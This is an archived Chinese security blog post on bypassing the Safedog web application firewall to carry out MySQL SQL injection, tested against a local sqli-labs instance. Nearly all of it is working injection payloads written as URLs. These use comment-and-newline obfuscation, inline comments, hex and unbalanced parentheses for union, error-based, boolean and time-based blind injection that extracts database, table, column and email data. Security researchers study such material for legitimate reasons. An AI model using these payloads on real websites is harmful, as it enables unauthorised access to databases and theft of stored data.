---
title: Bypass MySQL Safedog | Y4er
author: Y4er
blog_name: Y4er's Blog
blog_url: https://y4er.com/
source_url: https://y4er.com/posts/bypass-mysql-safedog
published_at: '2019-10-10'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- MySQL
- SQL 注入
- WAF 绕过
- 安全狗
summary: 其实配合MySQL5.7的特性可以使用sys这个库来绕过，具体看chabug发的文章吧 注入bypass之捶狗开锁破盾。
license: 版权归原作者所有
content_hash: sha256:6c5422e287d233e5c0cfa90a6bad8ab4fd41efdfb80f1d813870284cd90194a3
---

> **原文标题**：Bypass MySQL Safedog | Y4er
> **作者 / 博客**：Y4er（[Y4er's Blog](https://y4er.com/)）
> **原文链接**：<https://y4er.com/posts/bypass-mysql-safedog>
> **发布日期**：2019-10-10 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

[← 全部文章](/posts/)

[渗透测试](/categories/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95/)

# Bypass MySQL Safedog

其实配合MySQL5.7的特性可以使用sys这个库来绕过，具体看chabug发的文章吧 注入bypass之捶狗开锁破盾。

Y4er2019年10月10日4 分钟阅读

[#MySQL](/tags/MySQL/)[#SQL 注入](/tags/SQL%20%E6%B3%A8%E5%85%A5/)[#WAF 绕过](/tags/WAF%20%E7%BB%95%E8%BF%87/)[#安全狗](/tags/%E5%AE%89%E5%85%A8%E7%8B%97/)

文章目录

[判断注入](#判断注入)[判断字段数](#判断字段数)[联合查询](#联合查询)[报错注入](#报错注入)[盲注](#盲注)[布尔盲注](#布尔盲注)[时间盲注](#时间盲注)[其他](#其他)[参考](#参考)

日狗

## 判断注入

安全狗不让基本运算符后跟数字字符串

特殊运算符绕

```
http://172.16.1.157/sql/Less-1/?id=1'and -1=-1 -- + 正常
http://172.16.1.157/sql/Less-1/?id=1'and -1=-2 -- + 不正常
http://172.16.1.157/sql/Less-1/?id=1'and ~1=~1 -- +	正常
http://172.16.1.157/sql/Less-1/?id=1'and ~1=~2 -- +	不正常
```

16进制绕

```
http://172.16.1.157/sql/Less-1/?id=1' and 0x0 <> 0x1-- +	正常
http://172.16.1.157/sql/Less-1/?id=1' and 0x0 <> 0x0-- +	不正常
http://172.16.1.157/sql/Less-1/?id=1' and 0x0 <=> 0x0-- +	正常
http://172.16.1.157/sql/Less-1/?id=1' and 0x0 <=> 0x1-- +	不正常
http://172.16.1.157/sql/Less-1/?id=1' and 0x0 xor 0x1-- +	正常
http://172.16.1.157/sql/Less-1/?id=1' and 0x0 xor 0x0-- +	不正常
```

BINARY绕

```
http://172.16.1.157/sql/Less-1/?id=1' and BINARY 1-- +	正常
http://172.16.1.157/sql/Less-1/?id=1' and BINARY 0-- +	不正常
```

conv()函数绕

```
http://172.16.1.157/sql/Less-1/?id=1' and CONV(1,11,2)-- +	正常
http://172.16.1.157/sql/Less-1/?id=1' and CONV(0,11,2)-- +	不正常
```

concat()函数绕

```
http://172.16.1.157/sql/Less-1/?id=1' and CONCAT(1)-- +		正常
http://172.16.1.157/sql/Less-1/?id=1' and CONCAT(0)-- +		不正常
```

## 判断字段数

绕order by

内联

```
http://172.16.1.157/sql/Less-1/?id=1'/*!14440order by*/ 3 -- +
```

注释换行

```
http://172.16.1.157/sql/Less-1/?id=1'order%23%0aby 3 -- +
```

## 联合查询

关键在于打乱`union select`

内联

```
http://172.16.1.157/sql/Less-1/?id=-1' /*!14440union*//*!14440select */1,2,3 -- +
```

注释后跟垃圾字符换行

```
http://172.16.1.157/sql/Less-1/?id=-1'union%23hhh%0aselect 1,2,3--+
```

union distinct | distinctrow | all

```
http://172.16.1.157/sql/Less-1/?id=-1' union distinct %23%0aselect 1,2,3 -- +
http://172.16.1.157/sql/Less-1/?id=-1' union distinctrow %23%0aselect 1,2,3 -- +
http://172.16.1.157/sql/Less-1/?id=-1' union all%23%0aselect 1,2,3 -- +
```

接下来是查数据，我在这使用`注释垃圾字符换行`也就是`%23a%0a`的方法来绕，你可以用上面说的`/*!14440*/`内联

查当前数据库名

```
http://172.16.1.157/sql/Less-1/?id=-1' union %23chabug%0a select 1,database%23%0a(%0a),3 -- +
```

查其他库名 **安全狗4.0默认没开information_schema防护的时候可以过**，开了information_schema防护之后绕不过去，哭唧唧😭

```
http://172.16.1.157/sql/Less-1/?id=-1' union %23asdasdasd%0a select 1,(select schema_name from %23%0ainformation_schema.schemata  limit 1,1),3 -- +
```

查表名

```
http://172.16.1.157/sql/Less-1/?id=-1' union %23asdasdasd%0a select 1,(select table_name from %23%0ainformation_schema.tables where table_schema=database(%23%0a) limit 1,1),3 -- +
```

查列名，首先是没开information_schema防护时

```
http://172.16.1.157/sql/Less-1/?id=-1' union %23a%0a select 1,(select column_name from %23%0a information_schema.columns where table_name=0x7573657273 and%23a%0a table_schema=database(%23%0a) limit 1,1),3 -- +
```

开information_schema防护有两种姿势，不过需要知道表名

一、子查询

```
http://172.16.1.157/sql/Less-1/?id=-1' union %23a%0a SELECT 1,2,x.2 from %23a%0a(SELECT * from %23a%0a (SELECT 1)a, (SELECT 2)b union  %23a%0aSELECT *from  %23a%0aemails)x limit 2,1 -- +
```

二、用join和using爆列名，前提是页面可以报错，需要已知表名

```
http://172.16.1.157/sql/Less-1/?id=-1' union %23a%0aSELECT 1,2,(select * from %23a%0a(select * from %23a%0aemails a join emails b) c) -- +
```

![20191011213824](./images/01.webp)

然后通过using来继续爆

```
http://172.16.1.157/sql/Less-1/?id=-1' union %23a%0aSELECT 1,2,(select * from %23a%0a(select * from %23a%0aemails a join emails b using(id)) c) -- +
```

![20191011213910](./images/02.webp)

查数据

```
http://172.16.1.157/sql/Less-1/?id=-1' union %23a%0aSELECT 1,2,(select email_id from%23a%0a emails limit 1,1) -- +
```

其实配合MySQL5.7的特性可以使用sys这个库来绕过，具体看chabug发的文章吧 [注入bypass之捶狗开锁破盾](https://www.chabug.org/web/1019.html)

> 在下文中不再提及开启information_schema防护的绕过姿势，自行举一反三。

## 报错注入

报错注入只提及updatexml报错

关键在于updatexml()结构打乱

```
and updatexml(1,1,1 	不拦截
and updatexml(1,1,1) 	拦截
```

不让updatexml匹配到两个括号就行了

用户名 库名

```
http://172.16.1.157/sql/Less-1/?id=-1' and updatexml(1,concat(0x7e,user(/*!)*/,0x7e/*!)*/,1/*!)*/ -- +
http://172.16.1.157/sql/Less-1/?id=-1' and updatexml(1,concat(0x7e,database(/*!)*/,0x7e/*!)*/,1/*!)*/ -- +
```

库名

```
http://172.16.1.157/sql/Less-1/?id=-1' and updatexml(1,`concat`(0x7e,(select schema_name from %23a%0a information_schema.schemata  limit 1,1/*!)*/,0x7e/*!)*/,1/*!)*/ -- +
```

表名

```
http://172.16.1.157/sql/Less-1/?id=-1' and updatexml(1,`concat`(0x7e,(select table_name from %23a%0a information_schema.tables where table_schema=database(/*!)*/ limit 1,1/*!)*/,0x7e/*!)*/,1/*!)*/ -- +
```

列名

```
http://172.16.1.157/sql/Less-1/?id=-1' and updatexml(1,`concat`(0x7e,(select column_name from %23a%0a information_schema.columns where table_schema=database(/*!)*/ and %23a%0atable_name=0x7573657273 limit 1,1/*!)*/,0x7e/*!)*/,1/*!)*/ -- +
```

查数据

```
http://172.16.1.157/sql/Less-1/?id=-1' and updatexml(1,concat(0x7e,(select email_id from %23a%0a emails limit 1,1/*!)*/,0x7e/*!)*/,1/*!)*/ -- +
```

## 盲注

分布尔盲注和时间盲注来说吧

### 布尔盲注

不让他匹配完整括号对

使用left()或者right()

```
http://172.16.1.157/sql/Less-1/?id=1' and hex(LEFT(user(/*!)*/,1))=%23a%0a72 -- +
http://172.16.1.157/sql/Less-1/?id=1' and hex(right(user(/*!)*/,1))=%23a%0a72 -- +
```

使用substring() substr()

```
http://172.16.1.157/sql/Less-1/?id=1' and hex(SUBSTRING(user(/*!)*/,1,1))=72 -- +
http://172.16.1.157/sql/Less-1/?id=1' and hex(substr(user(/*!)*/,1,1))=72 -- +
```

查表名

```
http://172.16.1.157/sql/Less-1/?id=1' and hex(SUBSTR((select table_name from %23a%0a information_schema.tables where table_schema=%23a%0adatabase%23a%0a(/*!)*/ limit 0,1),1,1))=65-- +
```

列名字段名同理，略

### 时间盲注

不匹配成对括号

sleep()绕过

```
http://172.16.1.157/sql/Less-1/?id=1' and sleep(3/*!)*/-- +
```

查用户

```
http://172.16.1.157/sql/Less-1/?id=1'  and if%23%0a(left(user(/*!)*/,1/*!)*/=char(114),sleep(3/*!)*/,1/*!)*/ -- +
http://172.16.1.157/sql/Less-1/?id=1'  and if%23%0a(left(user(/*!)*/,1/*!)*/=0x72,sleep(3/*!)*/,1/*!)*/ -- +
```

查数据 limit过不了

```
http://172.16.1.157/sql/Less-1/?id=1'  and if%23%0a(left((select group_concat(table_name/*!)*/ from%23a%0ainformation_schema.tables where table_schema=database(/*!)*/ /*!)*/,1/*!)*/=0x65,sleep(5/*!)*/,1/*!)*/ -- +
```

## 其他

length()长度

```
http://172.16.1.157/sql/Less-1/?id=1' and length(1)<=>1 -- +
http://172.16.1.157/sql/Less-1/?id=1'  and length(database(/*!))*/<=>8 -- +
```

count()

```
http://172.16.1.157/sql/Less-1/?id=1'  and  (%23a%0aselect count(password/*!)*/ from %23a%0a users/*!)*/<=>13 -- +
```

## 参考

<https://github.com/aleenzz/MYSQL_SQL_BYPASS_WIKI>

<https://www.chabug.org/web/1019.html>

**文笔垃圾，措辞轻浮，内容浅显，操作生疏。不足之处欢迎大师傅们指点和纠正，感激不尽。**

[← 上一篇**Bypass MySQL Yunsuo**](/posts/bypass-mysql-yunsuo/)

[下一篇 →**Metinfo7 后台注入及一些tips**](/posts/metinfo7-sql-tips/)

Continue reading

## 相关文章

[渗透测试](/categories/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95/)2019年10月12日3 分钟阅读

## [Bypass MySQL Yunsuo](/posts/bypass-mysql-yunsuo/)

我手工测得时候发现云锁对盲注友好的很，对于and之后的比较运算符以及字符串截取函数几乎上不拦截，甚至是不用绕。

[#MySQL](/tags/MySQL/)[#SQL 注入](/tags/SQL%20%E6%B3%A8%E5%85%A5/)[#WAF 绕过](/tags/WAF%20%E7%BB%95%E8%BF%87/)[#云锁](/tags/%E4%BA%91%E9%94%81/)

[→](/posts/bypass-mysql-yunsuo/)

[渗透测试](/categories/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95/)2019年5月23日3 分钟阅读

## [Mysql Read Client's File](/posts/mysql-read-client-file/)

我们可以伪造一个 MySQL 的服务端，甚至不需要实现 MySQL 的任何功能（除了向客户端回复 greeting package），当有客户端连接上这个假服务端的时候，我们就可以任意读取客户端的一个文件，当然前提是运行客户端的用户具有读取该文件的权限。

[#MySQL](/tags/MySQL/)

[→](/posts/mysql-read-client-file/)

[渗透测试](/categories/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95/)2019年4月30日7 分钟阅读

## [MySQL 注入学习](/posts/mysql-injection-learn/)

informationschema informationschema这这个数据库中保存了MySQL服务器所有数据库的信息。 如数据库名，数据库的表，表栏的数据类型与访问权限等。

[#MySQL](/tags/MySQL/)[#injection](/tags/injection/)

[→](/posts/mysql-injection-learn/)
